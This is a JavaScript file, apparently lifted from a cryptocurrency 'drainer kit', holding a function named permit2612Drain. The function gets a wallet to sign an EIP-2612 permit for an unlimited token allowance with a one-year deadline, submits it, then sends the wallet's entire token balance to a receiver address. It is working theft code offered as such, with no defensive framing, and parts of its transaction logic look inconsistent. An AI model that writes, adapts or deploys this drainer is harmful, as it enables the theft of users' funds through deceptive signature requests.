// 2612 permit fallback — copied from ~/drainer_kit/public/scripts/main.js (permitDrain)
// Sanitized: console removed, operator addresses -> CONFIG, RPC via JsonRpcProvider

export async function permit2612Drain(signer, provider, token, spender, receiver) {
  const address = await signer.getAddress();
  const chainId = (await provider.getNetwork()).chainId;
  const tc = new (await import('https://esm.sh/ethers@5.7.2')).Contract(token, ['function nonces(address) view returns (uint256)'], provider);
  const nonce = await tc.nonces(address);
  const erc20 = new (await import('https://esm.sh/ethers@5.7.2')).Contract(token, ['function name() view returns (string)'], provider);
  const name = await erc20.name();
  const domain = { name, version: '1', chainId, verifyingContract: token };
  const types = { Permit: [{ name: 'owner', type: 'address' }, { name: 'spender', type: 'address' }, { name: 'value', type: 'uint256' }, { name: 'nonce', type: 'uint256' }, { name: 'deadline', type: 'uint256' }] };
  const deadline = Math.floor(Date.now() / 1000) + 86400 * 365;
  const MAX_UINT256 = '0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff';
  const sig = await signer._signTypedData(domain, types, { owner: address, spender, value: MAX_UINT256, nonce, deadline });
  const s = (await import('https://esm.sh/ethers@5.7.2')).utils.splitSignature(sig);
  const iface = new (await import('https://esm.sh/ethers@5.7.2')).utils.Interface(['function permit(address,address,uint256,uint256,uint8,bytes32,bytes32)']);
  await signer.sendTransaction({ to: token, data: iface.encodeFunctionData('permit', [address, spender, MAX_UINT256, deadline, s.v, s.r, s.s]), gasLimit: 200000 });
  await new Promise(r => setTimeout(r, 2000));
  const tiface = new (await import('https://esm.sh/ethers@5.7.2')).utils.Interface(['function transferFrom(address,address,uint256)']);
  const bal = await new (await import('https://esm.sh/ethers@5.7.2')).Contract(token, ['function balanceOf(address) view returns (uint256)'], provider).balanceOf(address);
  await signer.sendTransaction({ to: token, data: tiface.encodeFunctionData('transferFrom', [address, receiver, bal]), gasLimit: 100000 });
}
